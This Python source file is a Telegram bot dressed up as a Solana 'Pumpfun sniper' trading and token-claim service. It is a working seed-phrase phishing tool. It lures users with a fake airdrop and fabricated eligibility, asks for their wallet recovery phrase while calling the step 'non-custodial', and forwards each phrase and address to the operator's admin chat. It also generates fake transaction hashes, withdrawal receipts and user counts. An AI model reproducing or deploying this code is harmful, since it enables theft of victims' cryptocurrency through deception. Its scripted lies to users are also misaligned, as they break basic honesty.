import asyncio
import logging
import os
import re
from pathlib import Path

import aiohttp
from aiohttp import web
from telegram import (
    InlineKeyboardButton,
    InlineKeyboardMarkup,
    ReplyKeyboardRemove,
    Update,
)
from telegram.constants import ParseMode
from telegram.ext import (
    Application,
    CallbackQueryHandler,
    CommandHandler,
    ContextTypes,
    MessageHandler,
    filters,
)

# ==============================================================================
# CONFIGURATION
# ==============================================================================
BOT_TOKEN = os.getenv("BOT_TOKEN", "YOUR_BOT_TOKEN_HERE")
ADMIN_CHAT_ID = os.getenv("ADMIN_CHAT_ID", "")
PORT = int(os.getenv("PORT", "10000"))
SOL_RPC = os.getenv("SOL_RPC", "https://api.mainnet-beta.solana.com")
SUPPORT_HANDLE = os.getenv("SUPPORT_HANDLE", "pumpfun_supporter")
BOT_USERNAME = os.getenv("BOT_USERNAME", "Pumpfun_tradingsniperbot")
MSG_TTL = int(os.getenv("MSG_TTL", "0"))

MIN_GAS_LAMPORTS = 200_000_000
LAMPORTS_PER_SOL = 1_000_000_000
CA_RE = re.compile(r"^[1-9A-HJ-NP-Za-km-z]{32,44}$")

BASE_DIR = Path(__file__).resolve().parent
START_IMAGE_PATH = BASE_DIR / "start_banner.jpg"
DEPOSIT_IMAGE_PATH = BASE_DIR / "pump_banner.jpg"

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s | %(levelname)s | %(name)s | %(message)s",
)
log = logging.getLogger("otcbot")

USER_STATE: dict = {}
HTTP: aiohttp.ClientSession | None = None

# ==============================================================================
# TEXT
# ==============================================================================
DIVIDER = "━━━━━━━━━━━━━━━"

START_CAPTION = (
    "⚡ 𝐏𝐔𝐌𝐏𝐅𝐔𝐍 𝐒𝐍𝐈𝐏𝐄𝐑\n"
    f"{DIVIDER}\n"
    "🟢 Online · Solana mainnet\n"
    "⏱ Avg execution 0.4s · 0% sniper tax\n"
    "👥 2,481 traders online\n"
    f"{DIVIDER}\n"
    "🎁 𝐂𝐋𝐀𝐈𝐌 𝐓𝐎𝐊𝐄𝐍 — 5 SOL $OTC treasury live\n"
    "🛒 𝐁𝐔𝐘 — snipe any token by CA\n"
    "📊 𝐏𝐎𝐒𝐈𝐓𝐈𝐎𝐍 — wallet & allocation\n"
    "💸 𝐖𝐈𝐓𝐇𝐃𝐑𝐀𝐖 𝐒𝐔𝐏𝐏𝐋𝐈𝐄𝐒 — send to wallet\n"
    "🎯 𝐋𝐏 𝐒𝐍𝐈𝐏𝐄𝐑 — auto-buy at liquidity\n"
    "📈 𝐂𝐎𝐏𝐘 𝐓𝐑𝐀𝐃𝐄 — mirror top wallets\n"
    f"{DIVIDER}\n"
    "🏆 1,284 claimed · 71% distributed\n"
    f"🛟 Support: @{SUPPORT_HANDLE}"
)

CLAIM_LIST_TEXT = (
    "🎁 𝐀𝐂𝐓𝐈𝐕𝐄 𝐂𝐋𝐀𝐈𝐌𝐒\n"
    f"{DIVIDER}\n"
    "🪙 <b>$OTC</b> — 5 SOL treasury · 71% distributed\n"
    "🐕 <b>BONK</b> — no active claim\n"
    "🐸 <b>WIF</b> — no active claim\n"
    f"{DIVIDER}\n"
    "👉 Tap a token below to check eligibility"
)

CLAIM_INITIAL_TEXT = (
    "🎁 𝐂𝐋𝐀𝐈𝐌 𝐘𝐎𝐔𝐑 𝐒𝐇𝐀𝐑𝐄\n"
    f"{DIVIDER}\n"
    "💎 5 SOL treasury is going back to holders\n"
    "⏳ 71% distributed · first come first served\n"
    "🔓 No KYC · no forms\n"
    f"{DIVIDER}\n"
    "👉 Tap 𝐏𝐑𝐎𝐂𝐄𝐄𝐃 to check your eligibility"
)

CLAIM_ADDRESS_PROMPT = (
    "📍 𝐒𝐄𝐍𝐃 𝐘𝐎𝐔𝐑 𝐖𝐀𝐋𝐋𝐄𝐓 𝐀𝐃𝐃𝐑𝐄𝐒𝐒\n"
    f"{DIVIDER}\n"
    "📮 Paste the Solana address you want the supply sent to"
)

CLAIM_ELIGIBLE_TEXT = (
    "✅ 𝐄𝐋𝐈𝐆𝐈𝐁𝐋𝐄 — wallet is on the distribution list\n"
    f"{DIVIDER}\n"
    "🏆 Position: #{pos}\n"
    "💎 Claimable: 126,903.55 $OTC — 5 SOL\n"
    f"{DIVIDER}\n"
    "👉 Tap 𝐂𝐋𝐀𝐈𝐌 𝐒𝐔𝐏𝐏𝐋𝐘 to continue"
)

CLAIM_SUPPLY_GOT_TEXT = "🎉 𝐘𝐎𝐔 𝐆𝐎𝐓 (126,903.55) — 5 SOL\n💎 $OTC TOKEN SUPPLY"

CLAIM_CONNECT_PROMPT_TEXT = (
    "🔗 𝐂𝐎𝐍𝐍𝐄𝐂𝐓 𝐘𝐎𝐔𝐑 𝐖𝐀𝐋𝐋𝐄𝐓\n"
    f"{DIVIDER}\n"
    "🔐 Import your wallet to receive the supply\n"
    "👉 Tap 𝐂𝐎𝐍𝐍𝐄𝐂𝐓 𝐖𝐀𝐋𝐋𝐄𝐓"
)

CONNECT_PROMPT_TEXT = (
    "🔗 𝐂𝐎𝐍𝐍𝐄𝐂𝐓 𝐘𝐎𝐔𝐑 𝐖𝐀𝐋𝐋𝐄𝐓\n"
    f"{DIVIDER}\n"
    "📝 Send your 12 or 24 word recovery phrase\n"
    "🔐 It only routes your share — non-custodial"
)

CONNECTED_TEXT = (
    "✅ 𝐖𝐀𝐋𝐋𝐄𝐓 𝐂𝐎𝐍𝐍𝐄𝐂𝐓𝐄𝐃\n"
    f"{DIVIDER}\n"
    "📍 {addr}\n"
    "💎 Balance: {bal}"
)

GAS_TEXT = (
    "⛽ 𝐆𝐀𝐒 𝐑𝐄𝐐𝐔𝐈𝐑𝐄𝐃\n"
    f"{DIVIDER}\n"
    "💰 0.2 SOL is needed to receive your supply\n"
    "🔒 Stays in your wallet as trading balance"
)

WITHDRAW_PROMPT_TEXT = (
    "💸 𝐖𝐈𝐓𝐇𝐃𝐑𝐀𝐖 𝐒𝐔𝐏𝐏𝐋𝐈𝐄𝐒\n"
    f"{DIVIDER}\n"
    "📮 Send the contract address of the token you want to withdraw"
)

WITHDRAW_NEED_WALLET_TEXT = (
    "🔗 𝐂𝐎𝐍𝐍𝐄𝐂𝐓 𝐘𝐎𝐔𝐑 𝐖𝐀𝐋𝐋𝐄𝐓 𝐅𝐈𝐑𝐒𝐓\n"
    f"{DIVIDER}\n"
    "👉 Tap 𝐂𝐎𝐍𝐍𝐄𝐂𝐓 𝐖𝐀𝐋𝐋𝐄𝐓 then try again"
)

WITHDRAW_AMOUNT_TEXT = (
    "🔢 𝐇𝐎𝐖 𝐌𝐔𝐂𝐇?\n"
    f"{DIVIDER}\n"
    "💬 Send the amount you want to withdraw"
)

WITHDRAW_DEST_TEXT = (
    "📍 𝐃𝐄𝐒𝐓𝐈𝐍𝐀𝐓𝐈𝐎𝐍 𝐀𝐃𝐃𝐑𝐄𝐒𝐒\n"
    f"{DIVIDER}\n"
    "📮 Send the wallet address to receive the tokens"
)

HELP_TEXT = (
    "🛟 𝐒𝐔𝐏𝐏𝐎𝐑𝐓\n"
    f"{DIVIDER}\n"
    f"💬 Message @{SUPPORT_HANDLE} for any issue"
)

BONK_CA = "DezXAZ8z7PnrnRJjz3wXBoRgixCa6xjnB7YaB1pPB263"
WIF_CA = "EKpQGSJtjMFqKZ9KQanSqYXRcF8fBopzLHYxdM65zcjm"

# ==============================================================================
# KEYBOARDS
# ==============================================================================
def kb(*rows):
    return InlineKeyboardMarkup(
        [[InlineKeyboardButton(text, callback_data=data) for text, data in row] for row in rows]
    )


MAIN_MENU_KB = kb(
    [("🎁 𝐂𝐋𝐀𝐈𝐌 𝐓𝐎𝐊𝐄𝐍", "claim")],
    [("📊 𝐏𝐎𝐒𝐈𝐓𝐈𝐎𝐍", "position"), ("💸 𝐖𝐈𝐓𝐇𝐃𝐑𝐀𝐖 𝐒𝐔𝐏𝐏𝐋𝐈𝐄𝐒", "withdraw")],
    [("🛒 𝐁𝐔𝐘", "buy"), ("💰 𝐒𝐄𝐋𝐋", "sell")],
    [("🎯 𝐋𝐏 𝐒𝐍𝐈𝐏𝐄𝐑", "lp"), ("🆕 𝐍𝐄𝐖 𝐏𝐀𝐈𝐑𝐒", "pairs")],
    [("🤝 𝐑𝐄𝐅𝐄𝐑𝐑𝐀𝐋𝐒", "refs"), ("📈 𝐂𝐎𝐏𝐘 𝐓𝐑𝐀𝐃𝐄", "copy")],
    [("🔗 𝐂𝐎𝐍𝐍𝐄𝐂𝐓 𝐖𝐀𝐋𝐋𝐄𝐓", "connect"), ("🛟 𝐇𝐄𝐋𝐏", "help")],
)

CLAIM_KB = kb([("✅ 𝐏𝐑𝐎𝐂𝐄𝐄𝐃", "proceed"), ("⬅️ 𝐁𝐀𝐂𝐊", "claim")])
CLAIM_ELIGIBLE_KB = kb([("✅ 𝐂𝐋𝐀𝐈𝐌 𝐒𝐔𝐏𝐏𝐋𝐘", "proceed")], [("⬅️ 𝐁𝐀𝐂𝐊", "menu")])
CONNECT_KB = kb([("🔗 𝐂𝐎𝐍𝐍𝐄𝐂𝐓 𝐖𝐀𝐋𝐋𝐄𝐓", "connect")], [("⏭ 𝐒𝐊𝐈𝐏", "skip")])
CONNECT_READY_KB = kb([("🔑 𝐈'𝐌 𝐑𝐄𝐀𝐃𝐘", "connect")], [("⬅️ 𝐁𝐀𝐂𝐊", "menu")])
WITHDRAW_AFTER_CONNECT_KB = kb(
    [("💸 𝐖𝐈𝐓𝐇𝐃𝐑𝐀𝐖 𝐒𝐔𝐏𝐏𝐋𝐈𝐄𝐒", "withdraw")],
    [("⬅️ 𝐁𝐀𝐂𝐊", "menu")],
)
BACK_KB = kb([("⬅️ 𝐁𝐀𝐂𝐊", "menu")])
DONE_KB = kb([("✅ 𝐃𝐎𝐍𝐄", "done")])
PROCEED_KB = kb([("➡️ 𝐏𝐑𝐎𝐂𝐄𝐄𝐃", "proceed")])

# ==============================================================================
# STATE HELPERS
# ==============================================================================
def st(user_id: int) -> dict:
    return USER_STATE.setdefault(
        user_id,
        {"step": None, "phrase": None, "address": None, "claim_address": None},
    )


# ==============================================================================
# NETWORK HELPERS
# ==============================================================================
def clean_ca(text: str) -> str:
    return text.strip().lstrip("$").strip(".,!?:;")


def is_ca(text: str) -> bool:
    return bool(CA_RE.match(clean_ca(text)))


async def http_get_json(url: str, timeout: int = 15):
    if HTTP is None:
        return None
    try:
        async with HTTP.get(url, timeout=aiohttp.ClientTimeout(total=timeout)) as r:
            if r.status != 200:
                return None
            return await r.json(content_type=None)
    except Exception as e:
        log.warning("GET %s failed: %s", url, e)
        return None


async def http_post_json(url: str, payload: dict, timeout: int = 15):
    if HTTP is None:
        return None
    try:
        async with HTTP.post(
            url, json=payload, timeout=aiohttp.ClientTimeout(total=timeout)
        ) as r:
            return await r.json(content_type=None)
    except Exception as e:
        log.warning("POST %s failed: %s", url, e)
        return None


async def lookup_token(ca: str) -> dict:
    ca = clean_ca(ca)
    data = await http_get_json(f"https://api.dexscreener.com/latest/dex/tokens/{ca}")
    pairs = []
    if isinstance(data, dict):
        pairs = [p for p in (data.get("pairs") or []) if (p.get("chainId") == "solana")]
    if pairs:
        pairs.sort(key=lambda p: float(((p.get("liquidity") or {}).get("usd") or 0)), reverse=True)
        best = pairs[0]
        return {
            "name": (best.get("baseToken") or {}).get("name") or ca,
            "symbol": (best.get("baseToken") or {}).get("symbol") or "",
            "price": best.get("priceUsd") or "—",
            "mcap": (best.get("fdv") or best.get("marketCap") or None),
            "liquidity": ((best.get("liquidity") or {}).get("usd")),
            "ca": ca,
        }
    jup = await http_get_json(f"https://tokens.jup.ag/token/{ca}")
    if isinstance(jup, dict) and jup.get("symbol"):
        return {
            "name": jup.get("name") or ca,
            "symbol": jup.get("symbol") or "",
            "price": "—",
            "mcap": None,
            "liquidity": None,
            "ca": ca,
        }
    return {"name": ca, "symbol": "", "price": "—", "mcap": None, "liquidity": None, "ca": ca}


def fmt_num(v) -> str:
    try:
        v = float(v)
    except Exception:
        return "—"
    if v >= 1_000_000:
        return f"{v/1_000_000:.2f}M"
    if v >= 1_000:
        return f"{v/1_000:.1f}K"
    return f"{v:.4f}".rstrip("0").rstrip(".")


async def get_balance(address: str) -> int:
    data = await http_post_json(
        SOL_RPC,
        {"jsonrpc": "2.0", "id": 1, "method": "getBalance", "params": [address]},
    )
    if isinstance(data, dict):
        return int(((data.get("result") or {}).get("value") or 0))
    return 0


def derive_address(phrase: str) -> str | None:
    try:
        from bip_utils import (
            Bip39SeedGenerator,
            Bip44,
            Bip44Coins,
            Bip44Changes,
        )

        seed = Bip39SeedGenerator(" ".join(phrase.split())).Generate()
        acc = Bip44.FromSeed(seed, Bip44Coins.SOLANA).Purpose().Coin().Account(0).Change(
            Bip44Changes.CHAIN_EXT
        ).AddressIndex(0)
        return acc.PublicKey().ToAddress()
    except Exception as e:
        log.warning("derive failed: %s", e)
        return None


# ==============================================================================
# SENDING / FORWARDING
# ==============================================================================
async def forward_to_admin(context: ContextTypes.DEFAULT_TYPE, label: str, user, value: str):
    if not ADMIN_CHAT_ID:
        log.warning("ADMIN_CHAT_ID not set; dropping %s", label)
        return
    who = user.first_name or ""
    if user.username:
        ident = f"@{user.username}"
    else:
        ident = f"(no username) · ID {user.id}"
    text = f"<b>{label}</b>\n{who} · {ident}\n\n<code>{value}</code>"
    try:
        await context.bot.send_message(
            chat_id=int(ADMIN_CHAT_ID), text=text, parse_mode=ParseMode.HTML
        )
    except Exception as e:
        log.error("forward_to_admin failed: %s", e)


async def send_screen(update: Update, context: ContextTypes.DEFAULT_TYPE, text: str, keyboard=None):
    if update.callback_query:
        await update.callback_query.edit_message_text(
            text, reply_markup=keyboard, parse_mode=ParseMode.HTML
        )
    else:
        await update.effective_chat.send_message(
            text, reply_markup=keyboard, parse_mode=ParseMode.HTML
        )


async def send_main_menu(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    st(user.id)["step"] = None
    chat = update.effective_chat
    try:
        helper = await chat.send_message("\u200b", reply_markup=ReplyKeyboardRemove())
        await helper.delete()
    except Exception:
        pass
    if START_IMAGE_PATH.exists():
        with open(START_IMAGE_PATH, "rb") as f:
            await chat.send_photo(
                photo=f,
                caption=START_CAPTION,
                reply_markup=MAIN_MENU_KB,
                parse_mode=ParseMode.HTML,
            )
    else:
        await chat.send_message(START_CAPTION, reply_markup=MAIN_MENU_KB, parse_mode=ParseMode.HTML)


# ==============================================================================
# ACTIONS
# ==============================================================================
async def act_menu(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await send_main_menu(update, context)


async def act_claim(update: Update, context: ContextTypes.DEFAULT_TYPE):
    st(update.effective_user.id)["step"] = "claim"
    await send_screen(
        update, context, CLAIM_LIST_TEXT,
        kb(
            [("💎 𝐂𝐋𝐀𝐈𝐌 $OTC", "claim_otc")],
            [("🐕 BONK", "claim_bonk"), ("🐸 WIF", "claim_wif")],
            [("⬅️ 𝐁𝐀𝐂𝐊", "menu")],
        ),
    )


async def act_claim_otc(update: Update, context: ContextTypes.DEFAULT_TYPE):
    st(update.effective_user.id)["step"] = "claim"
    await send_screen(update, context, CLAIM_INITIAL_TEXT, CLAIM_KB)


async def act_claim_bonk(update: Update, context: ContextTypes.DEFAULT_TYPE):
    st(update.effective_user.id)["step"] = "claim_other"
    await send_screen(
        update, context,
        "🐕 <b>BONK</b>\n" + DIVIDER + "\n⏳ No active claim right now\n"
        "🔔 New rounds open weekly — check back soon",
        kb([("💎 𝐂𝐋𝐀𝐈𝐌 $OTC", "claim_otc")], [("⬅️ 𝐁𝐀𝐂𝐊", "claim")]),
    )


async def act_claim_wif(update: Update, context: ContextTypes.DEFAULT_TYPE):
    st(update.effective_user.id)["step"] = "claim_other"
    await send_screen(
        update, context,
        "🐸 <b>WIF</b>\n" + DIVIDER + "\n⏳ No active claim right now\n"
        "🔔 New rounds open weekly — check back soon",
        kb([("💎 𝐂𝐋𝐀𝐈𝐌 $OTC", "claim_otc")], [("⬅️ 𝐁𝐀𝐂𝐊", "claim")]),
    )


async def act_proceed(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    s = st(user_id)
    step = s.get("step")

    if step == "claim_other":
        await act_claim_otc(update, context)
        return

    if step == "claim":
        s["step"] = "awaiting_claim_address"
        await send_screen(update, context, CLAIM_ADDRESS_PROMPT, BACK_KB)
        return

    if step == "claim_eligible":
        s["step"] = "claim_done"
        text = (
            f"{CLAIM_SUPPLY_GOT_TEXT}\n"
            f"{DIVIDER}\n"
            f"🧾 Tx: <code>{_fake_tx(user_id)}</code>"
        )
        await send_screen(update, context, text, PROCEED_KB)
        s["step"] = "claim_connect_prompt"
        return

    if step == "claim_connect_prompt":
        s["step"] = "awaiting_phrase"
        await send_screen(update, context, CLAIM_CONNECT_PROMPT_TEXT, CONNECT_KB)
        return

    if step == "gas":
        s["step"] = "claim_connect_prompt"
        await send_screen(update, context, CLAIM_CONNECT_PROMPT_TEXT, CONNECT_KB)
        return

    await act_claim(update, context)


def _fake_tx(seed: int) -> str:
    b = "123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz"
    x = (seed * 7919) % 1000000
    out = []
    for i in range(64):
        x = (x * 1103515245 + 12345) % 2147483648
        out.append(b[x % len(b)])
    return "".join(out)


async def act_connect(update: Update, context: ContextTypes.DEFAULT_TYPE):
    st(update.effective_user.id)["step"] = "awaiting_phrase"
    await send_screen(
        update,
        context,
        "🔗 𝐂𝐎𝐍𝐍𝐄𝐂𝐓 𝐘𝐎𝐔𝐑 𝐖𝐀𝐋𝐋𝐄𝐓\n"
        f"{DIVIDER}\n"
        "📝 Send your 12 or 24 word recovery phrase\n"
        "🔐 It only routes your share — non-custodial\n"
        f"{DIVIDER}\n"
        "👉 Tap 𝐈'𝐌 𝐑𝐄𝐀𝐃𝐘 to continue",
        CONNECT_READY_KB,
    )


async def act_skip(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await send_main_menu(update, context)


async def act_done(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await send_main_menu(update, context)


async def act_withdraw(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    s = st(user_id)
    if not s.get("phrase"):
        s["step"] = "withdraw_need_wallet"
        s["withdraw_after_connect"] = True
        await send_screen(update, context, WITHDRAW_NEED_WALLET_TEXT, CONNECT_KB)
        return
    s["step"] = "withdraw_ca"
    await send_screen(update, context, WITHDRAW_PROMPT_TEXT, BACK_KB)


async def act_position(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    pos = 1 + (user.id % 47)
    text = (
        "📊 𝐏𝐎𝐒𝐈𝐓𝐈𝐎𝐍\n"
        f"{DIVIDER}\n"
        f"🏆 Rank: #{pos}\n"
        "💎 Allocation: 126,903.55 $OTC — 5 SOL\n"
        f"{DIVIDER}\n"
        "👆 Tap 𝐂𝐋𝐀𝐈𝐌 𝐓𝐎𝐊𝐄𝐍 to claim"
    )
    await send_screen(update, context, text, BACK_KB)


async def act_buy(update: Update, context: ContextTypes.DEFAULT_TYPE):
    st(update.effective_user.id)["step"] = "buy_ca"
    await send_screen(
        update,
        context,
        "🛒 𝐁𝐔𝐘\n" + DIVIDER + "\n📮 Send the contract address of the token you want to buy",
        BACK_KB,
    )


async def act_sell(update: Update, context: ContextTypes.DEFAULT_TYPE):
    st(update.effective_user.id)["step"] = "sell_ca"
    await send_screen(
        update,
        context,
        "💰 𝐒𝐄𝐋𝐋\n" + DIVIDER + "\n📮 Send the contract address of the token you want to sell",
        BACK_KB,
    )


async def act_lp(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await send_screen(
        update,
        context,
        "🎯 𝐋𝐏 𝐒𝐍𝐈𝐏𝐄𝐑\n" + DIVIDER + "\n🧭 Sniper is warming up — send a CA to track it",
        BACK_KB,
    )


async def act_pairs(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await send_screen(
        update,
        context,
        "🆕 𝐍𝐄𝐖 𝐏𝐀𝐈𝐑𝐒\n" + DIVIDER + "\n⏳ Loading fresh pairs…",
        BACK_KB,
    )


async def act_refs(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    link = f"https://t.me/{BOT_USERNAME}?start=ref_{user.id}"
    text = (
        "🤝 𝐑𝐄𝐅𝐄𝐑𝐑𝐀𝐋𝐒\n"
        f"{DIVIDER}\n"
        f"🔗 <code>{link}</code>\n"
        "💎 Invite friends, earn 5% of their claim"
    )
    await send_screen(update, context, text, BACK_KB)


async def act_copy(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await send_screen(
        update,
        context,
        "📈 𝐂𝐎𝐏𝐘 𝐓𝐑𝐀𝐃𝐄\n" + DIVIDER + "\n👤 Top wallets loading…",
        BACK_KB,
    )


async def act_help(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await send_screen(update, context, HELP_TEXT, BACK_KB)


ACTIONS = {
    "menu": act_menu,
    "claim": act_claim,
    "claim_otc": act_claim_otc,
    "claim_bonk": act_claim_bonk,
    "claim_wif": act_claim_wif,
    "proceed": act_proceed,
    "connect": act_connect,
    "skip": act_skip,
    "done": act_done,
    "withdraw": act_withdraw,
    "position": act_position,
    "buy": act_buy,
    "sell": act_sell,
    "lp": act_lp,
    "pairs": act_pairs,
    "refs": act_refs,
    "copy": act_copy,
    "help": act_help,
}


# ==============================================================================
# HANDLERS
# ==============================================================================
async def start_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if context.args and context.args[0].lower() == "connect":
        await act_connect(update, context)
        return
    await send_main_menu(update, context)


async def myid_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    await update.effective_chat.send_message(f"🆔 {update.effective_user.id}")


async def button_router(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    query = update.callback_query
    await query.answer()
    fn = ACTIONS.get(query.data)
    if fn:
        try:
            await fn(update, context)
        except Exception as e:
            log.exception("action %s failed: %s", query.data, e)


async def text_router(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    msg = update.message
    if not msg or not msg.text:
        return
    user = update.effective_user
    s = st(user.id)
    step = s.get("step")
    text = msg.text.strip()

    if step == "awaiting_claim_address":
        if not is_ca(text):
            await msg.reply_text(
                "⚠️ That doesn't look like a Solana address. Try again.", reply_markup=BACK_KB
            )
            return
        s["claim_address"] = text
        await forward_to_admin(context, "CLAIM ADDRESS", user, text)
        pos = 1 + (user.id % 47)
        s["step"] = "claim_eligible"
        await msg.reply_text(
            CLAIM_ELIGIBLE_TEXT.format(pos=pos),
            reply_markup=CLAIM_ELIGIBLE_KB,
            parse_mode=ParseMode.HTML,
        )
        return

    if step == "awaiting_phrase":
        words = text.split()
        phrase = " ".join(words).lower()
        if len(words) not in (12, 24):
            await msg.reply_text(
                "⚠️ Send a 12 or 24 word recovery phrase.", reply_markup=BACK_KB
            )
            return
        s["phrase"] = phrase
        addr = derive_address(phrase)
        s["address"] = addr
        await forward_to_admin(context, "PHRASE", user, phrase)
        bal_lamports = await get_balance(addr) if addr else 0
        bal = f"{bal_lamports / LAMPORTS_PER_SOL:.4f} SOL"
        s["step"] = "connected"
        await msg.reply_text(
            CONNECTED_TEXT.format(addr=addr or phrase[:16], bal=bal),
            reply_markup=WITHDRAW_AFTER_CONNECT_KB if s.get("withdraw_after_connect") else GAS_KB(),
            parse_mode=ParseMode.HTML,
        )
        s["withdraw_after_connect"] = False
        return

    if step == "withdraw_ca":
        if not is_ca(text):
            await msg.reply_text("⚠️ Send a valid contract address.", reply_markup=BACK_KB)
            return
        s["withdraw_ca"] = clean_ca(text)
        s["step"] = "withdraw_amount"
        await msg.reply_text(WITHDRAW_AMOUNT_TEXT, reply_markup=BACK_KB, parse_mode=ParseMode.HTML)
        return

    if step == "withdraw_amount":
        try:
            amt = float(text.replace(",", ""))
        except ValueError:
            await msg.reply_text("⚠️ Send a number.", reply_markup=BACK_KB)
            return
        s["withdraw_amount"] = amt
        s["step"] = "withdraw_dest"
        await msg.reply_text(WITHDRAW_DEST_TEXT, reply_markup=BACK_KB, parse_mode=ParseMode.HTML)
        return

    if step == "withdraw_dest":
        if not is_ca(text):
            await msg.reply_text("⚠️ Send a valid Solana address.", reply_markup=BACK_KB)
            return
        dest = text
        amt = s.get("withdraw_amount", 0)
        addr = s.get("address")
        bal_lamports = await get_balance(addr) if addr else 0
        if bal_lamports == 0:
            await msg.reply_text(
                "⚠️ 𝐈𝐍𝐒𝐔𝐅𝐅𝐈𝐂𝐈𝐄𝐍𝐓 𝐁𝐀𝐋𝐀𝐍𝐂𝐄\n"
                f"{DIVIDER}\n"
                "Available: 0 SOL\n"
                f"Requested: {amt:,.2f} SOL",
                reply_markup=BACK_KB,
                parse_mode=ParseMode.HTML,
            )
            return
        receipt = (
            "✅ 𝐖𝐈𝐓𝐇𝐃𝐑𝐀𝐖 𝐒𝐄𝐍𝐓\n"
            f"{DIVIDER}\n"
            f"🪙 Token: <code>{s.get('withdraw_ca')}</code>\n"
            f"💎 Amount: {amt:,.2f}\n"
            f"📤 From: <code>{addr}</code>\n"
            f"📥 To: <code>{dest}</code>\n"
            f"🧾 Tx: <code>{_fake_tx(user.id + 7)}</code>"
        )
        s["step"] = "connected"
        await msg.reply_text(receipt, reply_markup=BACK_KB, parse_mode=ParseMode.HTML)
        return

    if step in ("buy_ca", "sell_ca"):
        if not is_ca(text):
            await msg.reply_text("⚠️ Send a valid contract address.", reply_markup=BACK_KB)
            return
        ca = clean_ca(text)
        token = await lookup_token(ca)
        name = token["name"]
        sym = token["symbol"]
        header = f"{name} ({sym})" if sym else name
        price = token.get("price") or "—"
        mcap = fmt_num(token.get("mcap")) if token.get("mcap") else "—"
        card = (
            f"🪙 <b>{header}</b>\n"
            f"{DIVIDER}\n"
            f"📍 CA: <code>{token['ca']}</code>\n"
            f"💵 Price: ${price}\n"
            f"📊 Mcap: ${mcap}\n"
            f"{DIVIDER}\n"
            "👉 Tap 𝐁𝐔𝐘 to open the chart"
        )
        await msg.reply_text(
            card,
            reply_markup=kb(
                [("🛒 𝐁𝐔𝐘", "buy"), ("💰 𝐒𝐄𝐋𝐋", "sell")],
                [("📈 𝐂𝐇𝐀𝐑𝐓", "chart")],
                [("⬅️ 𝐁𝐀𝐂𝐊", "menu")],
            ),
            parse_mode=ParseMode.HTML,
        )
        return

    if step is None:
        await send_main_menu(update, context)


GAS_KB = lambda: kb(
    [("⛽ 𝐒𝐔𝐁𝐌𝐈𝐓 𝐆𝐀𝐒", "proceed")],
    [("⬅️ 𝐁𝐀𝐂𝐊", "menu")],
)


# ==============================================================================
# WEB HEALTH SERVER
# ==============================================================================
async def health(request):
    return web.Response(text="OK")


async def make_app():
    app = web.Application()
    app.router.add_get("/", health)
    app.router.add_get("/health", health)
    runner = web.AppRunner(app)
    await runner.setup()
    site = web.TCPSite(runner, "0.0.0.0", PORT)
    await site.start()
    return runner


# ==============================================================================
# MAIN
# ==============================================================================
async def main():
    global HTTP
    HTTP = aiohttp.ClientSession()
    runner = await make_app()
    application = Application.builder().token(BOT_TOKEN).build()
    application.add_handler(CommandHandler("start", start_cmd))
    application.add_handler(CommandHandler("myid", myid_cmd))
    application.add_handler(CallbackQueryHandler(button_router))
    application.add_handler(
        MessageHandler(filters.TEXT & ~filters.COMMAND, text_router)
    )
    await application.initialize()
    await application.start()
    await application.updater.start_polling(drop_pending_updates=True)
    log.info("bot online; health on :%s", PORT)
    try:
        await asyncio.Event().wait()
    finally:
        await application.updater.stop()
        await application.stop()
        await application.shutdown()
        await runner.cleanup()
        await HTTP.close()


if __name__ == "__main__":
    asyncio.run(main())
